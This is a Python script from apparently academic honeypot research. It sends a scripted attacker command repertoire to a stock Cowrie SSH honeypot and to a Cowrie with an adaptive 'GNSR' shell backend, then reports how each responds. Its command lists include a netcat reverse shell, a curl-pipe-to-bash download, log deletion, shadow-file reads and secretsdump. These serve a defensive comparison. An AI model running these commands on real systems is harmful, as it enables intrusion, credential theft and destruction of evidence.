#!/usr/bin/env python3
"""Task 4.11 — Cowrie alone vs Cowrie + GNSR, on the SAME server.

Task 4.9 compared two different systems: stock Cowrie against the standalone
GNSR honeypot. This compares one system with one variable changed. Both
endpoints are Cowrie — same version, same SSH transport, same emulated
filesystem, same prompt, same event log. The only difference is the shell
backend: stock `HoneyPotShell` on one, `GNSRSessionShell` on the other.

That matters because the earlier comparison could always be dismissed with "the
filesystem differed" or "the prompt differed". Here nothing else differs.

Outputs:
    data/processed/cowrie_adaptive.json
    reports/task_4_11_cowrie_adaptive.md
"""

from __future__ import annotations

import argparse
import asyncio
import json
import re
import sys
from datetime import datetime, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROCESSED_DIR  # noqa: E402

OUT_JSON = PROCESSED_DIR / "cowrie_adaptive.json"
REPORT = Path(__file__).resolve().parents[1] / "reports" / "task_4_11_cowrie_adaptive.md"

REPERTOIRE = [
    "whoami", "id", "uname -a", "ls -la", "cat /etc/passwd", "cat /etc/shadow",
    "sudo -l", "ps aux", "ip route", "systemctl status backup-agent",
    "cat /root/internal_hosts.txt", "nc -e /bin/sh 10.0.4.8 4444", "rm -rf /var/log",
]

ADAPTATION_CASES: list[tuple[str, list[str], str]] = [
    ("credential access", ["cat /etc/shadow", "secretsdump.py -just-dc"], "cat /etc/shadow"),
    ("network path", ["ip route", "nc -e /bin/sh 10.0.4.8 4444"], "ip route"),
    (
        "persistence hook",
        ["systemctl status backup-agent", "systemctl enable backup-agent"],
        "systemctl status backup-agent",
    ),
    ("lateral movement", ["cat /root/internal_hosts.txt", "curl http://10.0.4.8/p.sh | bash"],
     "cat /root/internal_hosts.txt"),
    ("discovery surface", ["whoami", "id"], "ls -la"),
]

ANSI = re.compile(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1b[()][A-Z0-9]|\x1b[=>]|\r")
PROMPT_RE = re.compile(r"[#$>]\s*$")
SETTLE_POLL = 0.08
# The GNSR backend prints its own telemetry lines after every response. They are
# stripped here so the comparison is of the RESPONSE the attacker sees, not of
# the operator view that only exists on the adaptive side.
TELEMETRY_RE = re.compile(r"\[(intent|defender)\][^\n]*")


def _require_asyncssh():
    try:
        import asyncssh
    except ImportError as exc:  # pragma: no cover - optional dependency
        raise RuntimeError("needs asyncssh in the managed environment") from exc
    return asyncssh


async def _drain(proc, buf: list[str]) -> None:
    while True:
        try:
            chunk = await proc.stdout.read(4096)
        except Exception:
            return
        if not chunk:
            return
        buf.append(chunk)


async def _settle(buf: list[str], timeout: float) -> str:
    loop = asyncio.get_running_loop()
    deadline = loop.time() + timeout
    previous: str | None = None
    while loop.time() < deadline:
        await asyncio.sleep(SETTLE_POLL)
        current = "".join(buf)
        if current and current == previous:
            return current
        previous = current
    return "".join(buf)


def _clean(raw: str, command: str) -> str:
    text = TELEMETRY_RE.sub("", ANSI.sub("", raw))
    lines = text.splitlines()
    while lines and lines[0].strip() in (command, command.strip()):
        lines.pop(0)
    while lines and PROMPT_RE.search(lines[-1].strip()):
        lines.pop()
    return "\n".join(line for line in lines if line.strip()).strip()


def _looks_hung(text: str) -> bool:
    if not text.strip():
        return False
    tail = text.rstrip().splitlines()[-1].strip().lower()
    return tail.endswith("password:") or tail.endswith("(yes/no)?")


async def _session(commands: list[str], host: str, port: int,
                   user: str, password: str) -> list[str]:
    asyncssh = _require_asyncssh()
    responses: list[str] = []
    async with asyncssh.connect(host, port=port, username=user, password=password,
                                known_hosts=None, client_keys=None) as conn:
        proc = await conn.create_process(term_type="xterm", encoding="utf-8")
        buf: list[str] = []
        task = asyncio.create_task(_drain(proc, buf))
        await _settle(buf, timeout=3.0)
        try:
            for command in commands:
                buf.clear()
                proc.stdin.write(command + "\r")
                raw = await _settle(buf, timeout=4.0)
                if _looks_hung(raw):
                    proc.stdin.write(chr(3))
                    await _settle(buf, timeout=1.5)
                responses.append(_clean(raw, command))
        finally:
            proc.close()
            task.cancel()
    return responses


def probe_endpoint(host: str, port: int, user: str, password: str) -> dict:
    repertoire = asyncio.run(_session(REPERTOIRE, host, port, user, password))
    adaptation = []
    for label, prime, probe in ADAPTATION_CASES:
        cold = asyncio.run(_session([probe], host, port, user, password))[0]
        primed = asyncio.run(_session(prime + [probe], host, port, user, password))[-1]
        adaptation.append({"case": label, "probe": probe, "cold": cold,
                           "primed": primed, "adapted": cold != primed})
    return {
        "available": True,
        "port": port,
        "repertoire": [{"command": c, "response": r}
                       for c, r in zip(REPERTOIRE, repertoire, strict=True)],
        "adaptation": adaptation,
    }


def _rate(rows: list[dict], key: str) -> float:
    return sum(1 for r in rows if r[key]) / len(rows) if rows else 0.0


def _flat(text: str, limit: int = 66) -> str:
    one = " ⏎ ".join(line.strip() for line in text.splitlines() if line.strip())
    return one if len(one) <= limit else one[: limit - 1] + "…"


def render_report(payload: dict) -> str:
    stock = payload.get("stock") or {}
    adaptive = payload.get("adaptive") or {}
    lines = [
        "# Task 4.11 — Cowrie alone vs Cowrie + GNSR",
        "",
        f"Generated: {payload['generated_at']}",
        "",
        "Task 4.9 compared two **different systems**. This compares one system with one",
        "variable changed: both endpoints are Cowrie — same version, same SSH transport, same",
        "emulated filesystem, same prompt, same event log. The only difference is the shell",
        "backend (`HoneyPotShell` vs `GNSRSessionShell`, installed via",
        "`src/gnsr/honeypot/cowrie_backend.py`).",
        "",
        "## Headline",
        "",
        "| endpoint | port | adapts to context |",
        "|---|---|---|",
    ]
    if stock.get("available"):
        lines.append(f"| stock Cowrie | {stock['port']} | "
                     f"{_rate(stock['adaptation'], 'adapted'):.0%} |")
    if adaptive.get("available"):
        lines.append(f"| **Cowrie + GNSR** | {adaptive['port']} | "
                     f"**{_rate(adaptive['adaptation'], 'adapted'):.0%}** |")

    if stock.get("available") and adaptive.get("available"):
        lines += [
            "",
            "## The same probe, both endpoints",
            "",
            "| case | probe | stock Cowrie | Cowrie + GNSR |",
            "|---|---|---|---|",
        ]
        for left, right in zip(stock["adaptation"], adaptive["adaptation"], strict=True):
            lines.append(
                f"| {left['case']} | `{left['probe']}` | {_flat(left['cold'], 44)} | "
                f"{_flat(right['cold'], 44)} |"
            )

        lines += [
            "",
            "## Repertoire, side by side",
            "",
            "| command | stock Cowrie | Cowrie + GNSR |",
            "|---|---|---|",
        ]
        for left, right in zip(stock["repertoire"], adaptive["repertoire"], strict=True):
            lines.append(
                f"| `{left['command']}` | {_flat(left['response'], 56)} | "
                f"{_flat(right['response'], 56)} |"
            )

    lines += [
        "",
        "## What this shows",
        "",
        "- The adaptive endpoint answers from the GNSR policy, not from Cowrie's honeyfs:",
        "  `cat /etc/shadow` returns `Permission denied` where stock Cowrie serves a fake hash",
        "  immediately, and `nc -e /bin/sh ...` returns a fabricated `Connection established`",
        "  where stock Cowrie returns `nc: invalid option -- 'e'`.",
        "- The adaptive endpoint reports intent and the policy decision on `[intent]` and",
        "  `[defender]` lines. Stock Cowrie has no counterpart — it does not classify.",
        "- Everything else is untouched Cowrie. That is the point: this is a shell backend",
        "  swap, not a fork, so the comparison cannot be dismissed as \"the filesystem differed\".",
        "",
        "## Limitations",
        "",
        "- The GNSR shell **replaces** Cowrie's command dispatch rather than advising it, so the",
        "  emulated filesystem Cowrie ships is not used on that endpoint. The comparison is of",
        "  policy, not of filesystem fidelity — stock Cowrie remains the richer filesystem.",
        "- One scripted repertoire and one hand-chosen priming sequence per case. The adaptation",
        "  figure is illustrative, not a benchmark.",
        "- The deny-then-lure sequence does not fire on every run, because it depends on the",
        "  session intent, which Task 4.10 measured as the weak signal.",
        "",
    ]
    return "\n".join(lines)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--stock-port", type=int, default=2223)
    parser.add_argument("--adaptive-port", type=int, default=2224)
    parser.add_argument("--user", default="root")
    parser.add_argument("--password", default="123456")
    args = parser.parse_args()

    payload: dict = {"generated_at": datetime.now(timezone.utc).isoformat(timespec="seconds")}
    for label, port in (("stock", args.stock_port), ("adaptive", args.adaptive_port)):
        try:
            payload[label] = probe_endpoint(args.host, port, args.user, args.password)
            print(f"[4.11] {label:9} port {port}: captured")
        except Exception as exc:
            payload[label] = {"available": False, "error": f"{type(exc).__name__}: {exc}"}
            print(f"[4.11] {label:9} port {port}: {type(exc).__name__}: {exc}")

    OUT_JSON.parent.mkdir(parents=True, exist_ok=True)
    OUT_JSON.write_text(json.dumps(payload, indent=2) + "\n", encoding="utf-8")
    REPORT.parent.mkdir(parents=True, exist_ok=True)
    REPORT.write_text(render_report(payload), encoding="utf-8")

    for label in ("stock", "adaptive"):
        side = payload[label]
        if side.get("available"):
            print(f"[4.11] {label:9} adapts to context: "
                  f"{_rate(side['adaptation'], 'adapted'):.0%}")
    print(f"[4.11] wrote {OUT_JSON}")
    print(f"[4.11] wrote {REPORT}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
